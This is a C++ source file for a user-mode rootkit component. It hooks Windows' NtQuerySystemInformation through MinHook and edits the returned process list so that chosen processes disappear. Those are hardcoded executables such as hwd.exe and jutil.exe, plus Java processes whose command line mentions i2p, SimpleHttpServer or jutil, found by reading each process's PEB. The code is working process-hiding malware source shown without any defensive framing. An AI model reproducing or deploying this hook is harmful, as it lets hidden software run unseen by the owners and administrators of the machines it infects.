#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <winternl.h>
#include <set>
#include <vector>
#include "../minhook/include/MinHook.h"

typedef NTSTATUS (NTAPI*pNtQuerySystemInformation)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

using NtQuerySystemInformation_t = int (WINAPI*)(SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

NtQuerySystemInformation_t originalNtQuerySystemInformation = nullptr;

static std::set<std::wstring> set = {L"svchost.exe", L"firefox.exe", L"hwd.exe"}; // debug
// static std::set<std::wstring> set = {L"hwd.exe", L"hw2.exe", L"hwd3.exe", L"hwd4.exe", L"jutil.exe", L"hwdutil.exe"};
static std::set<std::wstring> setContains = {L"jutil", L"restart", L"SimpleHttpServer", L"i2p"};

typedef NTSTATUS (NTAPI*pNtQueryInformationProcess)(HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);

std::wstring GetProcessCommandLineW(DWORD pid) {
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!hProcess)
        return L"";
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto NtQueryInformationProcess = (pNtQueryInformationProcess)
            GetProcAddress(ntdll, "NtQueryInformationProcess");
    PROCESS_BASIC_INFORMATION pbi;
    NTSTATUS status = NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), nullptr);
    if (status != 0) {
        CloseHandle(hProcess);
        return L"";
    }
    PEB peb;
    if (!ReadProcessMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), nullptr)) {
        CloseHandle(hProcess);
        return L"";
    }
    RTL_USER_PROCESS_PARAMETERS procParams;
    if (!ReadProcessMemory(hProcess, peb.ProcessParameters, &procParams, sizeof(procParams), nullptr)) {
        CloseHandle(hProcess);
        return L"";
    }

    std::vector<wchar_t> buffer(
        procParams.CommandLine.Length / sizeof(wchar_t) + 1
    );

    if (!ReadProcessMemory(hProcess, procParams.CommandLine.Buffer, buffer.data(), procParams.CommandLine.Length,
                           nullptr)) {
        CloseHandle(hProcess);
        return L"";
    }
    CloseHandle(hProcess);
    return std::wstring(buffer.data());
}

bool contains(PWSTR text, const wchar_t *search) {
    return wcsstr(text, search) != nullptr;
}

boolean check(PWSTR buffer, DWORD pid) {
    if (contains(buffer, L"java")) {
        std::wstring cmd = GetProcessCommandLineW(pid);
        for (auto it = setContains.begin();
             it != setContains.end();) {
            if (cmd.contains(*it) || cmd.length() == 0) {
                return true;
            } else {
                ++it;
            }
        }
        return false;
    } else {
        return set.contains(buffer);
    }
}

void modifyBuffer(PVOID buffer) {
    BYTE *ptr = (BYTE *) buffer;
    ULONG *lastOffset = 0;
    while (true) {
        // int k = 100;
        // int j = 10;
        // k -= j * 10;
        // int m = 100;
        // int y = m / k;
        auto spi = (SYSTEM_PROCESS_INFORMATION *) ptr;
        if (spi->ImageName.Buffer != nullptr //&& _wcsicmp(spi->ImageName.Buffer, L"svchost.exe") == 0
            && check(spi->ImageName.Buffer, (DWORD) (ULONG_PTR) spi->UniqueProcessId)
        ) {
            if (spi->NextEntryOffset == 0) {
                *lastOffset = 0;
            } else {
                *lastOffset += spi->NextEntryOffset;
            }
        } else {
            lastOffset = &spi->NextEntryOffset;
        }
        // конец списка
        if (spi->NextEntryOffset == 0)
            break;

        // переход к следующему элементу
        ptr += spi->NextEntryOffset;
    }
}

int WINAPI HookedNtQuerySystemInformation(SYSTEM_INFORMATION_CLASS sysInfo, PVOID buffer, ULONG size, PULONG sizePtr) {
    NTSTATUS status = originalNtQuerySystemInformation(sysInfo, buffer, size, sizePtr);
    if (buffer != nullptr && sysInfo == SystemProcessInformation) {
        __try {
            modifyBuffer(buffer);
        } __except (EXCEPTION_EXECUTE_HANDLER) {
            std::cout << "Unknown exception!" << std::endl;
        }
        // try {
        //     modifyBuffer(buffer);
        // } catch (std::exception &e) {
        //     std::cout << e.what() << std::endl;
        // } catch (...) {
        //     std::cout << "Unknown exception!" << std::endl;
        // }
    }
    return status;
}

class ProcessHook {
private:
    void installHook() {
        MH_Initialize();
        auto ntdll = GetModuleHandleA("ntdll.dll");
        auto NtQuerySystemInformation = (pNtQuerySystemInformation) GetProcAddress(ntdll, "NtQuerySystemInformation");
        MH_CreateHook(
            reinterpret_cast<LPVOID>(NtQuerySystemInformation),
            reinterpret_cast<LPVOID>(&HookedNtQuerySystemInformation),
            reinterpret_cast<void **>(&originalNtQuerySystemInformation)
        );
        MH_EnableHook(reinterpret_cast<LPVOID>(NtQuerySystemInformation));
    }

    void removeHook() {
        auto ntdll = GetModuleHandleA("ntdll.dll");
        auto NtQuerySystemInformation = (pNtQuerySystemInformation) GetProcAddress(ntdll, "NtQuerySystemInformation");
        MH_DisableHook(reinterpret_cast<LPVOID>(NtQuerySystemInformation));
        MH_RemoveHook(reinterpret_cast<LPVOID>(NtQuerySystemInformation));
    }

public:
    int getProcessesNT() {
        auto ntdll = GetModuleHandleA("ntdll.dll");
        auto NtQuerySystemInformation = (pNtQuerySystemInformation) GetProcAddress(ntdll, "NtQuerySystemInformation");
        ULONG size = 0;
        // 1. узнать размер буфера
        NTSTATUS status0 = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS) 5, nullptr, 0, &size);
        std::wcout << L"status1 = 0x" << std::hex << status0 << std::endl;
        std::wcout << L"size = " << std::dec << size << std::endl;
        BYTE *buffer = (BYTE *) malloc(size);
        // 2. получить данные
        NTSTATUS status = NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS) 5, buffer, size, &size);
        if (status != 0) {
            std::cout << "Failed\n";
            return 1;
        }
        std::wcout << L"status2 = 0x" << std::hex << status << std::endl;
        std::wcout << L"Got process list" << std::endl;

        BYTE *ptr = buffer;
        while (true) {
            auto spi = (SYSTEM_PROCESS_INFORMATION *) ptr;

            // имя процесса (может быть пустым)
            if (spi->ImageName.Buffer) {
                std::wcout << spi->ImageName.Buffer << L"  PID: " << (DWORD) (ULONG_PTR) spi->UniqueProcessId <<
                        std::endl;
            } else {
                std::wcout << L"[Idle/System]" << L" PID: " << (DWORD) (ULONG_PTR) spi->UniqueProcessId << std::endl;
            }

            // конец списка
            if (spi->NextEntryOffset == 0)
                break;

            // переход к следующему элементу
            ptr += spi->NextEntryOffset;
        }

        free(buffer);
        return 0;
    }

    void removeHooks() {
        removeHook();
    }

    int getProcesses() {
        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snapshot == INVALID_HANDLE_VALUE) {
            std::cout << "Snapshot failed\n";
            return 1;
        }
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(PROCESSENTRY32);
        if (Process32First(snapshot, &pe)) {
            do {
                std::wcout << L"PID: " << pe.th32ProcessID << L" | Name: " << pe.szExeFile << std::endl;
            } while (
                Process32Next(snapshot, &pe)
            );
        }
        CloseHandle(snapshot);
        return 0;
    }

    ProcessHook();

    ~ProcessHook();
};

ProcessHook::ProcessHook() {
    installHook();
}

ProcessHook::~ProcessHook() {
    removeHook();
}
